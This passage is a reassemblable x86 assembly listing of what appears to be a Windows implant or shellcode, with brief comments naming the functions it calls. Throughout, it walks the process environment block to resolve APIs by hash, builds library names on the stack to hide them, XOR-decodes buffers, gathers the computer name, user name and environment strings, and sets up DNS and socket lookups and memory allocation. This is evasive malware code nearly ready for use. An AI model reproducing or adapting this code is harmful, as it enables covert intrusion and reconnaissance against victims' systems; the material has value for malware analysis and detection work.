.L1c0e:
    mov eax, dword ptr [eax + 0x30]
.L1c11:
    mov eax, dword ptr [eax + 0x18]
.L1c14:
    mov dword ptr [esp], eax
.L1c17:
    call dword ptr [esp + 0xc4]
.L1c1e:
    sub esp, 0xc
.L1c21:
    mov edx, dword ptr [esp + 0x18c]
.L1c28:
    mov eax, dword ptr fs:[0x18]
.L1c2e:
    mov dword ptr [esp + 8], edx
.L1c32:
    mov dword ptr [esp + 4], 0
.L1c3a:
    mov eax, dword ptr [eax + 0x30]
.L1c3d:
    mov eax, dword ptr [eax + 0x18]
.L1c40:
    mov dword ptr [esp], eax
.L1c43:
    call dword ptr [esp + 0xc4]
.L1c4a:
    sub esp, 0xc
.L1c4d:
    mov eax, dword ptr [esp + 0x15c]
.L1c54:
    test eax, eax
.L1c56:
    je .L1e2f
.L1c5c:
    mov edx, dword ptr fs:[0x18]
.L1c63:
    mov dword ptr [esp + 8], eax
.L1c67:
    mov dword ptr [esp + 4], 0
.L1c6f:
    mov eax, dword ptr [edx + 0x30]
.L1c72:
    mov eax, dword ptr [eax + 0x18]
.L1c75:
    mov dword ptr [esp], eax
.L1c78:
    call dword ptr [esp + 0xc4]
.L1c7f:
    sub esp, 0xc
.L1c82:
    mov dword ptr [esp + 4], 0xffffffff
.L1c8a:
    mov dword ptr [esp], 0xffffffff
/* wait logic: WaitForSingleObject((HANDLE)-1, INFINITE) [stack args -1, -1] (blocking wait variant) */
.L1c91:
    call dword ptr [esp + 0xb4]   /* wait call: WaitForSingleObject((HANDLE)-1, INFINITE) [stack args -1, -1] (blocking wait variant) */
.L1c98:
    sub esp, 8
.L1c9b:
    mov dword ptr [esp], 0
.L1ca2:
    call dword ptr [esp + 0xc0]
.L1ca9:
    sub esp, 4
.L1cac:
    add esp, 0x32c
.L1cb2:
    pop ebx
.L1cb3:
    pop esi
.L1cb4:
    pop edi
.L1cb5:
    pop ebp
.L1cb6:
    ret
.L1cb7:
    lea edx, [eax - 1]
.L1cba:
    cmp edx, 1
.L1cbd:
    jbe .L1ef3
.L1cc3:
    cmp eax, 3
.L1cc6:
    je .L1f6c
.L1ccc:
    mov edx, dword ptr [esi + 0x10]
.L1ccf:
    test edx, edx
.L1cd1:
    je .L1a24
.L1cd7:
    mov ecx, dword ptr [esi + 0xc]
.L1cda:
    test ecx, ecx
.L1cdc:
    je short .L1cfb
.L1cde:
    xor eax, eax
.L1ce0:
    jmp short .L1ceb
.L1ce2:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1ce8:
    mov edx, dword ptr [esi + 0x10]
.L1ceb:
    xor byte ptr [edx + eax], cl
.L1cee:
    mov ecx, dword ptr [esi + 0xc]
.L1cf1:
    add eax, 1
.L1cf4:
    cmp ecx, eax
.L1cf6:
    ja short .L1ce8
.L1cf8:
    mov eax, dword ptr [esi + 8]
.L1cfb:
    cmp eax, 4
.L1cfe:
    je .L20ac
.L1d04:
    lea edx, [eax - 5]
.L1d07:
    cmp edx, 1
.L1d0a:
    jbe .L2003
.L1d10:
    cmp eax, 7
.L1d13:
    jne .L1a24
.L1d19:
    mov eax, dword ptr [esp + 0x64]
.L1d1d:
    mov dword ptr [esp + 4], 0x1eb88720   /* API hash 0x1eb88720 -> GetEnvironmentStringsA */
.L1d25:
    mov dword ptr [esp], ebx
.L1d28:
    mov dword ptr [esp + 8], eax
.L1d2c:
    call .Lfa0
.L1d31:
    mov dword ptr [esp + 4], 0x218882e6   /* API hash 0x218882e6 -> FreeEnvironmentStringsA */
.L1d39:
    mov dword ptr [esp + 0x94], eax
.L1d40:
    mov eax, dword ptr [esp + 0x64]
.L1d44:
    mov dword ptr [esp], ebx
.L1d47:
    mov dword ptr [esp + 8], eax
.L1d4b:
    call .Lfa0
.L1d50:
    mov dword ptr [esp + 0x98], eax
.L1d57:
    call dword ptr [esp + 0x94]
.L1d5e:
    mov ebp, eax
.L1d60:
    test eax, eax
.L1d62:
    je .L1a24
.L1d68:
    cmp byte ptr [eax], 0
.L1d6b:
    mov edi, eax
.L1d6d:
    jne short .L1d89
.L1d6f:
    jmp short .L1dce
.L1d71:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1d78:
    mov dword ptr [esp], edi
.L1d7b:
    call .L2450
.L1d80:
    lea edi, [edi + eax + 1]
.L1d84:
    cmp byte ptr [edi], 0
.L1d87:
    je short .L1dce
.L1d89:
    mov eax, dword ptr [esi + 0x10]
.L1d8c:
    mov dword ptr [esp], edi
.L1d8f:
    mov dword ptr [esp + 4], eax
.L1d93:
    call .L2480
.L1d98:
    test eax, eax
.L1d9a:
    je short .L1d78
.L1d9c:
    mov dword ptr [esp + 0x2c], eax
.L1da0:
    mov eax, dword ptr [esi + 0x10]
.L1da3:
    mov dword ptr [esp], eax
.L1da6:
    call .L2450
.L1dab:
    mov edx, dword ptr [esp + 0x2c]
.L1daf:
    lea edi, [edx + eax + 1]
.L1db3:
    mov dword ptr [esp], edi
.L1db6:
    call .L2450
.L1dbb:
    mov dword ptr [esp], edi
.L1dbe:
    mov dword ptr [esp + 4], eax
.L1dc2:
    call .L1610
.L1dc7:
    mov dword ptr [esp + 0x15c], eax
.L1dce:
    mov dword ptr [esp], ebp
.L1dd1:
    call dword ptr [esp + 0x98]
.L1dd8:
    sub esp, 4
.L1ddb:
    jmp .L1a24
.L1de0:
    mov dword ptr [esp + 4], edx
.L1de4:
    mov dword ptr [esp + 8], eax
.L1de8:
    mov dword ptr [esp], ebx
.L1deb:
    call .Ldb0
.L1df0:
    jmp .L1a19
.L1df5:
    mov edx, dword ptr [esp + 0x17c]
.L1dfc:
    mov eax, dword ptr [esp + 0x180]
.L1e03:
    mov dword ptr [esp + 4], 8
.L1e0b:
    lea eax, [edx + eax - 8]
.L1e0f:
    mov dword ptr [esp], eax
.L1e12:
    call .L1610
.L1e17:
    mov dword ptr [esp + 0x2c], 8
.L1e1f:
    mov edx, dword ptr [esp + 0x15c]
.L1e26:
    mov dword ptr [esp + 0x30], eax
.L1e2a:
    jmp .L1a4a
.L1e2f:
    mov ebx, dword ptr [esp + 0x30]
.L1e33:
    mov eax, dword ptr fs:[0x18]
.L1e39:
    mov dword ptr [esp + 8], ebx
.L1e3d:
    mov dword ptr [esp + 4], 0
.L1e45:
    mov eax, dword ptr [eax + 0x30]
.L1e48:
    mov eax, dword ptr [eax + 0x18]
.L1e4b:
    mov dword ptr [esp], eax
.L1e4e:
    call dword ptr [esp + 0xc4]
.L1e55:
    sub esp, 0xc
.L1e58:
    mov eax, dword ptr [esp + 0x15c]
.L1e5f:
    jmp .L1c5c
.L1e64:
    lea eax, [edx + eax - 0x10]
.L1e68:
    jmp .L1b49
.L1e6d:
    mov ebp, dword ptr [esp + 0x17c]
.L1e74:
    mov edx, dword ptr [esp + 0x180]
.L1e7b:
    lea ecx, [ebp + edx - 8]
.L1e7f:
    mov ebp, dword ptr [esp + 0x2c]
.L1e83:
    mov dword ptr [esp + 0x38], ecx
.L1e87:
    test ebp, ebp
.L1e89:
    jle short .L1edb
.L1e8b:
    mov eax, ecx
.L1e8d:
    mov edx, ecx
.L1e8f:
    mov ecx, ebp
.L1e91:
    mov dword ptr [esp + 0x3c], esi
.L1e95:
    add ecx, eax
.L1e97:
    xor ebp, ebp
.L1e99:
    xor eax, eax
.L1e9b:
    mov esi, ecx
.L1e9d:
    mov ecx, edi
.L1e9f:
    movzx edi, byte ptr [esp + 0x37]
.L1ea4:
    jmp short .L1eb8
.L1ea6:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1ead:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L1eb0:
    movzx ecx, byte ptr [esp + eax + 0x190]
.L1eb8:
    add eax, 1
.L1ebb:
    xor byte ptr [edx], cl
.L1ebd:
    cmp eax, 4
.L1ec0:
    cmove eax, ebp
.L1ec3:
    add edx, 1
.L1ec6:
    cmp esi, edx
.L1ec8:
    jne short .L1eb0
.L1eca:
    mov eax, edi
.L1ecc:
    mov esi, dword ptr [esp + 0x3c]
.L1ed0:
    mov byte ptr [esp + 0x37], al
.L1ed4:
    mov eax, dword ptr [esp + 0x188]
.L1edb:
    mov edi, dword ptr [esp + 0x2c]
.L1edf:
    mov edx, dword ptr [esp + 0x18c]
.L1ee6:
    mov dword ptr [esp + 0x10], edi
.L1eea:
    mov edi, dword ptr [esp + 0x38]
.L1eee:
    jmp .L1a84
.L1ef3:
    mov eax, dword ptr [esp + 0x64]
.L1ef7:
    mov dword ptr [esp + 4], 0xe1d4e82b   /* API hash 0xe1d4e82b -> GetComputerNameExA */
.L1eff:
    mov dword ptr [esp], ebx
.L1f02:
    mov dword ptr [esp + 8], eax
.L1f06:
    call .Lfa0
.L1f0b:
    mov dword ptr [esp + 4], 0x104
.L1f13:
    mov dword ptr [esp], 0
.L1f1a:
    mov dword ptr [esp + 0xb0], eax
.L1f21:
    call .L1610
.L1f26:
    xor edx, edx
.L1f28:
    lea ecx, [esp + 0x190]
.L1f2f:
    mov dword ptr [esp + 0x190], 0x104
.L1f3a:
    cmp dword ptr [esi + 8], 1
.L1f3e:
    mov dword ptr [esp + 0x15c], eax
.L1f45:
    sete dl
.L1f48:
    mov dword ptr [esp + 8], ecx
.L1f4c:
    add edx, 1
.L1f4f:
    mov dword ptr [esp + 4], eax
.L1f53:
    mov dword ptr [esp], edx
.L1f56:
    call dword ptr [esp + 0xb0]
.L1f5d:
    sub esp, 0xc
.L1f60:
    mov eax, dword ptr [esp + 0x15c]
.L1f67:
    jmp .L1a2b
.L1f6c:
    lea eax, [esp + 0x190]
.L1f73:
    mov dword ptr [esp], ebx
.L1f76:
    mov dword ptr [esp + 8], 0
.L1f7e:
    mov dword ptr [esp + 4], eax
.L1f82:
    mov dword ptr [esp + 0x190], 0x61766461   /* literal "adva" */
.L1f8d:
    mov dword ptr [esp + 0x194], 0x32336970   /* literal "pi32" */
.L1f98:
    mov byte ptr [esp + 0x198], 0
.L1fa0:
    call .Le60
.L1fa5:
    mov dword ptr [esp + 0x6c], eax
.L1fa9:
    test eax, eax
.L1fab:
    je .L1a24
.L1fb1:
    mov dword ptr [esp + 8], eax
.L1fb5:
    mov dword ptr [esp + 4], 0x81b69007   /* API hash 0x81b69007 -> GetUserNameA */
.L1fbd:
    mov dword ptr [esp], ebx
.L1fc0:
    call .Lfa0
.L1fc5:
    mov dword ptr [esp + 4], 0x104
.L1fcd:
    mov dword ptr [esp], 0
.L1fd4:
    mov dword ptr [esp + 0x78], eax
.L1fd8:
    call .L1610
.L1fdd:
    lea edx, [esp + 0x48]
.L1fe1:
    mov dword ptr [esp + 0x48], 0x104
.L1fe9:
    mov dword ptr [esp + 0x15c], eax
.L1ff0:
    mov dword ptr [esp + 4], edx
.L1ff4:
    mov dword ptr [esp], eax
.L1ff7:
    call dword ptr [esp + 0x78]
.L1ffb:
    sub esp, 8
.L1ffe:
    jmp .L1a24
.L2003:
    lea eax, [esp + 0x190]
.L200a:
    mov dword ptr [esp], ebx
.L200d:
    mov edi, 0x6970
.L2012:
    mov dword ptr [esp + 8], 0
.L201a:
    mov dword ptr [esp + 4], eax
.L201e:
    mov dword ptr [esp + 0x190], 0x61736e64   /* literal "dnsa" */
.L2029:
    mov word ptr [esp + 0x194], di
.L2031:
    mov byte ptr [esp + 0x196], 0
.L2039:
    call .Le60
.L203e:
    mov dword ptr [esp + 4], 0xf9ca48e2   /* API hash 0xf9ca48e2 -> DnsQuery_A */
.L2046:
    mov dword ptr [esp + 8], eax
.L204a:
    mov dword ptr [esp], ebx
.L204d:
    mov dword ptr [esp + 0x74], eax
.L2051:
    call .Lfa0
.L2056:
    mov dword ptr [esp + 4], 0x1d49c73a   /* API hash 0x1d49c73a -> DnsFree */
.L205e:
    mov dword ptr [esp + 0x8c], eax
.L2065:
    mov eax, dword ptr [esp + 0x74]
.L2069:
    mov dword ptr [esp], ebx
.L206c:
    mov dword ptr [esp + 8], eax
.L2070:
    call .Lfa0
.L2075:
    cmp dword ptr [esi + 8], 6
.L2079:
    mov edx, 0x10
.L207e:
    mov dword ptr [esp + 0x90], eax
.L2085:
    mov eax, 5
.L208a:
    cmove eax, edx
.L208d:
    mov edx, dword ptr [esi + 0x10]
.L2090:
    mov dword ptr [esp], ebx
.L2093:
    mov dword ptr [esp + 8], edx
.L2097:
    mov dword ptr [esp + 4], eax
.L209b:
    call .Leb0
.L20a0:
    mov dword ptr [esp + 0x15c], eax
.L20a7:
    jmp .L1a2b
.L20ac:
    lea eax, [esp + 0x48]
.L20b0:
    mov dword ptr [esp], ebx
.L20b3:
    mov ebp, 0x3233
.L20b8:
    mov dword ptr [esp + 8], 0
.L20c0:
    mov dword ptr [esp + 4], eax
.L20c4:
    mov dword ptr [esp + 0x48], 0x5f327377   /* literal "ws2_" */
.L20cc:
    mov word ptr [esp + 0x4c], bp
.L20d1:
    mov byte ptr [esp + 0x4e], 0
.L20d6:
    call .Le60
.L20db:
    mov dword ptr [esp + 4], 0x5470cdbf   /* API hash 0x5470cdbf -> WSAStartup */
.L20e3:
    mov dword ptr [esp + 8], eax
.L20e7:
    mov dword ptr [esp], ebx
.L20ea:
    mov dword ptr [esp + 0x70], eax
.L20ee:
    call .Lfa0
.L20f3:
    mov dword ptr [esp + 4], 0x2d595d7c   /* API hash 0x2d595d7c -> WSACleanup; literal "|]Y-" */
.L20fb:
    mov dword ptr [esp + 0x7c], eax
.L20ff:
    mov eax, dword ptr [esp + 0x70]
.L2103:
    mov dword ptr [esp], ebx
.L2106:
    mov dword ptr [esp + 8], eax
.L210a:
    call .Lfa0
.L210f:
    mov dword ptr [esp + 4], 0x33aefb42   /* API hash 0x33aefb42 -> gethostbyname */
.L2117:
    mov dword ptr [esp + 0x80], eax
.L211e:
    mov eax, dword ptr [esp + 0x70]
.L2122:
    mov dword ptr [esp], ebx
.L2125:
    mov dword ptr [esp + 8], eax
.L2129:
    call .Lfa0
.L212e:
    mov dword ptr [esp + 4], 0xc8fb9a2c   /* API hash 0xc8fb9a2c -> inet_ntoa */
.L2136:
    mov dword ptr [esp + 0x84], eax
.L213d:
    mov eax, dword ptr [esp + 0x70]
.L2141:
    mov dword ptr [esp], ebx
.L2144:
    mov dword ptr [esp + 8], eax
.L2148:
    call .Lfa0
.L214d:
    mov dword ptr [esp], 0x202
.L2154:
    mov dword ptr [esp + 0x88], eax
.L215b:
    lea eax, [esp + 0x190]
.L2162:
    mov dword ptr [esp + 4], eax
.L2166:
    call dword ptr [esp + 0x7c]
.L216a:
    sub esp, 8
.L216d:
    test eax, eax
.L216f:
    jne short .L21ba
.L2171:
    mov eax, dword ptr [esi + 0x10]
.L2174:
    mov dword ptr [esp], eax
.L2177:
    call dword ptr [esp + 0x84]
.L217e:
    sub esp, 4
.L2181:
    test eax, eax
.L2183:
    je short .L21ba
.L2185:
    mov eax, dword ptr [eax + 0xc]
.L2188:
    mov eax, dword ptr [eax]
.L218a:
    test eax, eax
.L218c:
    je short .L21ba
.L218e:
    mov eax, dword ptr [eax]
.L2190:
    mov dword ptr [esp], eax
.L2193:
    call dword ptr [esp + 0x88]
.L219a:
    sub esp, 4
.L219d:
    mov edi, eax
.L219f:
    mov dword ptr [esp], eax
.L21a2:
    call .L2450
.L21a7:
    mov dword ptr [esp], edi
.L21aa:
    mov dword ptr [esp + 4], eax
.L21ae:
    call .L1610
.L21b3:
    mov dword ptr [esp + 0x15c], eax
.L21ba:
    call dword ptr [esp + 0x80]
.L21c1:
    mov eax, dword ptr [esp + 0x15c]
.L21c8:
    jmp .L1a2b
.L21cd:
    nop
.L21ce:
    nop
.L21cf:
    nop
.L21d0:
    push ebp
.L21d1:
    push edi
.L21d2:
    push esi
.L21d3:
    push ebx
.L21d4:
    sub esp, 0x3c
.L21d7:
    mov ebp, dword ptr [esp + 0x60]
.L21db:
    mov edi, dword ptr [esp + 0x50]
.L21df:
    mov esi, dword ptr [esp + 0x54]
.L21e3:
    mov ebx, dword ptr [esp + 0x64]
.L21e7:
    mov edx, dword ptr [ebp + 0x128]
.L21ed:
    test edx, edx
.L21ef:
    jne short .L2208
.L21f1:
    mov eax, dword ptr [esi]
.L21f3:
    test eax, eax
.L21f5:
    je .L22a0
.L21fb:
    add esp, 0x3c
.L21fe:
    pop ebx
.L21ff:
    pop esi
.L2200:
    pop edi
.L2201:
    pop ebp
.L2202:
    ret
.L2203:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L2207:
    nop
.L2208:
    mov dword ptr [esp + 8], 1
.L2210:
    mov eax, dword ptr [ebp + 0x12c]
.L2216:
    mov dword ptr [esp], ebp
.L2219:
    mov dword ptr [esp + 4], eax
.L221d:
    call .Le60
.L2222:
    mov dword ptr [edi], eax
.L2224:
    add eax, dword ptr [eax + 0x3c]
.L2227:
    mov ecx, dword ptr [eax + 0x50]
.L222a:
    mov edx, dword ptr [eax + 0x2c]
.L222d:
    mov eax, dword ptr [eax + 0x1c]
.L2230:
    mov dword ptr [ebx + 0x38], edx
.L2233:
    mov dword ptr [ebx + 0x34], eax
.L2236:
    mov dword ptr [ebx + 0x30], ecx
.L2239:
    mov dword ptr [esp + 4], ecx
.L223d:
    mov eax, dword ptr [edi]
.L223f:
    mov dword ptr [esp + 0x28], ecx
.L2243:
    mov dword ptr [esp], eax
.L2246:
    call .L1610
.L224b:
    mov dword ptr [ebx + 0x2c], eax
.L224e:
    mov eax, dword ptr [edi]
.L2250:
    test eax, eax
.L2252:
    je short .L21f1
.L2254:
    mov dword ptr [ebx + 0x28], eax
.L2257:
    lea eax, [esp + 0x2c]
.L225b:
    mov dword ptr [esp + 0x14], eax
.L225f:
    lea eax, [esp + 0x28]
.L2263:
    mov dword ptr [esp + 0x10], 4
.L226b:
    mov dword ptr [esp + 0xc], eax
.L226f:
    mov dword ptr [esp + 8], edi
.L2273:
    mov dword ptr [esp + 4], 0xffffffff
.L227b:
    mov dword ptr [esp], ebp
.L227e:
    mov dword ptr [esp + 0x2c], 0
.L2286:
    call .L2980
.L228b:
    test eax, eax
.L228d:
    jne short .L22a0
.L228f:
    mov eax, dword ptr [edi]
.L2291:
    mov dword ptr [esi], eax
.L2293:
    test eax, eax
.L2295:
    jne .L21fb
.L229b:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L229f:
    nop
.L22a0:
    mov eax, dword ptr [ebp]
.L22a3:
    mov dword ptr [esp + 4], 0xdf411511   /* API hash 0xdf411511 -> NtAllocateVirtualMemory */
.L22ab:
    mov dword ptr [esp], ebp
.L22ae:
    mov dword ptr [esp + 8], eax
.L22b2:
    call .Lfa0
.L22b7:
    mov dword ptr [ebp + 0xa4], eax
.L22bd:
    mov dword ptr [esp + 8], 1
.L22c5:
    mov dword ptr [esp + 4], 0
.L22cd:
    mov dword ptr [esp], eax
.L22d0:
    call .L1520
.L22d5:
    mov word ptr [ebp + 0xa8], ax
.L22dc:
    mov eax, dword ptr [ebp + 0xa4]
.L22e2:
    mov dword ptr [esp], eax
.L22e5:
    call .L11d0
.L22ea:
    mov dword ptr [ebp + 0xac], eax
.L22f0:
    mov eax, dword ptr [esp + 0x5c]
.L22f4:
    mov dword ptr [esp + 0x18], 4
.L22fc:
    mov dword ptr [esp + 0x10], eax
.L2300:
    mov eax, dword ptr [esp + 0x58]
.L2304:
    mov dword ptr [esp + 0x14], 0x3000
.L230c:
    mov dword ptr [esp + 0xc], 0
.L2314:
    mov dword ptr [esp + 8], eax
.L2318:
    mov dword ptr [esp + 4], 0xffffffff
.L2320:
    mov dword ptr [esp], ebp
.L2323:
    call .L2770
.L2328:
    test eax, eax
.L232a:
    jne .L21fb
.L2330:
    mov eax, dword ptr [esp + 0x58]
.L2334:
    mov eax, dword ptr [eax]
.L2336:
    mov dword ptr [esi], eax
.L2338:
    add esp, 0x3c
.L233b:
    pop ebx
.L233c:
    pop esi
.L233d:
    pop edi
.L233e:
    pop ebp
.L233f:
    ret
.L2340:
    push ebp
.L2341:
    xor ecx, ecx
.L2343:
    push edi
.L2344:
    push esi
.L2345:
    push ebx
.L2346:
    sub esp, 0xc
.L2349:
    mov eax, dword ptr [esp + 0x20]
.L234d:
    test eax, eax
.L234f:
    je short .L23ad
.L2351:
    lea edx, [eax + 1]
.L2354:
    movzx eax, byte ptr [eax]
.L2357:
    test al, al
.L2359:
    je short .L23ad
.L235b:
    xor ecx, ecx
.L235d:
    xor ebx, ebx
.L235f:
    mov ebp, edx
.L2361:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2368:
    mov edx, eax
.L236a:
    mov esi, ecx
.L236c:
    mov edi, ebx
.L236e:
    add ebp, 1
.L2371:
    shl esi, 4
.L2374:
    and edx, 0xf
.L2377:
    shld edi, ecx, 4
.L237b:
    mov byte ptr [esp], dl
.L237e:
    mov edx, eax
.L2380:
    sar al, 3
.L2383:
    sar dl, 6
.L2386:
    and eax, 8
.L2389:
    add dl, byte ptr [esp]
.L238c:
    or eax, edx
.L238e:
    movsx eax, al
.L2391:
    cdq
.L2392:
    mov dword ptr [esp], eax
.L2395:
    or eax, esi
.L2397:
    mov dword ptr [esp + 4], edx
.L239b:
    mov ecx, eax
.L239d:
    mov eax, dword ptr [esp + 4]
.L23a1:
    or eax, edi
.L23a3:
    mov ebx, eax
.L23a5:
    movzx eax, byte ptr [ebp - 1]
.L23a9:
    test al, al
.L23ab:
    jne short .L2368
.L23ad:
    add esp, 0xc
.L23b0:
    mov eax, ecx
.L23b2:
    pop ebx
.L23b3:
    pop esi
.L23b4:
    pop edi
.L23b5:
    pop ebp
.L23b6:
    ret
.L23b7:
    nop
.L23b8:
    nop
.L23b9:
    nop
.L23ba:
    nop
.L23bb:
    nop
.L23bc:
    nop
.L23bd:
    nop
.L23be:
    nop
.L23bf:
    nop
.L23c0:
    push edi
.L23c1:
    push esi
.L23c2:
    mov eax, dword ptr [esp + 0xc]
.L23c6:
    mov esi, dword ptr [esp + 0x10]
.L23ca:
    mov ecx, dword ptr [esp + 0x14]
.L23ce:
    test eax, eax
.L23d0:
    je short .L23f0
.L23d2:
    test esi, esi
.L23d4:
    je short .L23f0
.L23d6:
    lea edx, [eax + ecx]
.L23d9:
    mov edi, eax
.L23db:
    test ecx, ecx
.L23dd:
    je short .L23e5
.L23df:
    nop
.L23e0:
    movsb
.L23e1:
    cmp edi, edx
.L23e3:
    jne short .L23e0
.L23e5:
    pop esi
.L23e6:
    pop edi
.L23e7:
    ret
.L23e8:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L23ef:
    nop
.L23f0:
    xor eax, eax
.L23f2:
    pop esi
.L23f3:
    pop edi
.L23f4:
    ret
.L23f5:
    nop
.L23f6:
    nop
.L23f7:
    nop
.L23f8:
    nop
.L23f9:
    nop
.L23fa:
    nop
.L23fb:
    nop
.L23fc:
    nop
.L23fd:
    nop
.L23fe:
    nop
.L23ff:
    nop
.L2400:
    push esi
.L2401:
    xor eax, eax
.L2403:
    push ebx
.L2404:
    mov ebx, dword ptr [esp + 0xc]
.L2408:
    mov esi, dword ptr [esp + 0x10]
.L240c:
    test ebx, ebx
.L240e:
    je short .L2438
.L2410:
    test esi, esi
.L2412:
    jne short .L2427
.L2414:
    jmp short .L2438
.L2416:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L241d:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L2420:
    add eax, 1
.L2423:
    cmp dl, cl
.L2425:
    jne short .L2440
.L2427:
    movzx edx, byte ptr [ebx + eax]
.L242b:
    movzx ecx, byte ptr [esi + eax]
.L242f:
    test dl, dl
.L2431:
    jne short .L2420
.L2433:
    movzx eax, cl
.L2436:
    neg eax
.L2438:
    pop ebx
.L2439:
    pop esi
.L243a:
    ret
.L243b:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L243f:
    nop
.L2440:
    movzx eax, dl
.L2443:
    pop ebx
.L2444:
    pop esi
.L2445:
    sub eax, ecx
.L2447:
    ret
.L2448:
    nop
.L2449:
    nop
.L244a:
    nop
.L244b:
    nop
.L244c:
    nop
.L244d:
    nop
.L244e:
    nop
.L244f:
    nop
.L2450:
    mov edx, dword ptr [esp + 4]
.L2454:
    xor eax, eax
.L2456:
    test edx, edx
.L2458:
    je short .L2470
.L245a:
    cmp byte ptr [edx], 0
.L245d:
    je short .L2478
.L245f:
    nop
.L2460:
    add eax, 1
.L2463:
    cmp byte ptr [edx + eax], 0
.L2467:
    jne short .L2460
.L2469:
    ret
.L246a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2470:
    ret
.L2471:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2478:
    ret
.L2479:
    nop
.L247a:
    nop
.L247b:
    nop
.L247c:
    nop
.L247d:
    nop
.L247e:
    nop
.L247f:
    nop
.L2480:
    push esi
.L2481:
    push ebx
.L2482:
    mov ecx, dword ptr [esp + 0xc]
.L2486:
    mov ebx, dword ptr [esp + 0x10]
.L248a:
    test ecx, ecx
.L248c:
    je short .L24d0
.L248e:
    test ebx, ebx
.L2490:
    je short .L24d0
.L2492:
    movzx esi, byte ptr [ebx]
.L2495:
    mov eax, ecx
.L2497:
    mov edx, esi
.L2499:
    test dl, dl
.L249b:
    jne short .L24a3
.L249d:
    jmp short .L24ca
.L249f:
    nop
.L24a0:
    add ecx, 1
.L24a3:
    movzx eax, byte ptr [ecx]
.L24a6:
    test al, al
.L24a8:
    je short .L24d0
.L24aa:
    mov edx, esi
.L24ac:
    cmp dl, al
.L24ae:
    jne short .L24a0
.L24b0:
    xor eax, eax
.L24b2:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L24b8:
    cmp byte ptr [ecx + eax], dl
.L24bb:
    jne short .L24a0
.L24bd:
    add eax, 1
.L24c0:
    movzx edx, byte ptr [ebx + eax]
.L24c4:
    test dl, dl
.L24c6:
    jne short .L24b8
.L24c8:
    mov eax, ecx
.L24ca:
    pop ebx
.L24cb:
    pop esi
.L24cc:
    ret
.L24cd:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L24d0:
    xor eax, eax
.L24d2:
    pop ebx
.L24d3:
    pop esi
.L24d4:
    ret
.L24d5:
    nop
.L24d6:
    nop
.L24d7:
    nop
.L24d8:
    nop
.L24d9:
    nop
.L24da:
    nop
.L24db:
    nop
.L24dc:
    nop
.L24dd:
    nop
.L24de:
    nop
.L24df:
    nop
.L24e0:
    mov eax, dword ptr [esp + 4]
.L24e4:
    test eax, eax
.L24e6:
    je short .L24f0
.L24e8:
    .byte 0xe9,0x13,0x00,0x00,0x00   /* jmp 0x2500 */
.L24ed:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L24f0:
    xor eax, eax
.L24f2:
    ret
.L24f3:
    nop
.L24f4:
    nop
.L24f5:
    nop
.L24f6:
    nop
.L24f7:
    nop
.L24f8:
    nop
.L24f9:
    nop
.L24fa:
    nop
.L24fb:
    nop
.L24fc:
    nop
.L24fd:
    nop
.L24fe:
    nop
.L24ff:
    nop
.L2500:
    cmp word ptr [eax], 0
.L2504:
    je short .L2545
.L2506:
    xor edx, edx
.L2508:
    jmp short .L2530
.L250a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2510:
    cmp word ptr [eax + edx*2 + 4], 0
.L2516:
    lea ecx, [edx + 2]
.L2519:
    je short .L253b
.L251b:
    cmp word ptr [eax + edx*2 + 6], 0
.L2521:
    lea ecx, [edx + 3]
.L2524:
    je short .L253b
.L2526:
    add edx, 4
.L2529:
    cmp word ptr [eax + edx*2], 0
.L252e:
    je short .L2540
.L2530:
    cmp word ptr [eax + edx*2 + 2], 0
.L2536:
    lea ecx, [edx + 1]
.L2539:
    jne short .L2510
.L253b:
    mov eax, ecx
.L253d:
    ret
.L253e:
    .byte 0x66,0x90   /* nop */
.L2540:
    mov ecx, edx
.L2542:
    mov eax, ecx
.L2544:
    ret
.L2545:
    xor ecx, ecx
.L2547:
    jmp short .L253b
.L2549:
    nop
.L254a:
    nop
.L254b:
    nop
.L254c:
    nop
.L254d:
    nop
.L254e:
    nop
.L254f:
    nop
.L2550:
    push ebp
.L2551:
    push edi
.L2552:
    push esi
.L2553:
    push ebx
.L2554:
    sub esp, 0x1c
.L2557:
    mov ebp, dword ptr [esp + 0x34]
.L255b:
    mov esi, dword ptr [esp + 0x30]
.L255f:
    mov dword ptr [esp + 4], 0x34
.L2567:
    mov dword ptr [esp], 0
.L256e:
    call .L1610
.L2573:
    mov edx, dword ptr [ebp + 4]
.L2576:
    mov ebx, eax
.L2578:
    mov eax, dword ptr [ebp]
.L257b:
    mov dword ptr [ebx + 4], edx
.L257e:
    mov dword ptr [ebx], eax
.L2580:
    mov eax, dword ptr [ebp + 8]
.L2583:
    mov dword ptr [ebx + 8], eax
.L2586:
    mov eax, dword ptr [ebp + 0xc]
.L2589:
    mov dword ptr [ebx + 0xc], eax
.L258c:
    test eax, eax
.L258e:
    jne .L2690
.L2594:
    mov edi, 0x11
.L2599:
    add edi, ebp
.L259b:
    mov eax, dword ptr [edi]
.L259d:
    mov dword ptr [ebx + 0x14], eax
.L25a0:
    mov eax, dword ptr [edi + 4]
.L25a3:
    mov dword ptr [ebx + 0x18], eax
.L25a6:
    mov eax, dword ptr [edi + 8]
.L25a9:
    mov dword ptr [ebx + 0x1c], eax
.L25ac:
    test eax, eax
.L25ae:
    jne .L2668
.L25b4:
    mov eax, 0xd
.L25b9:
    add edi, eax
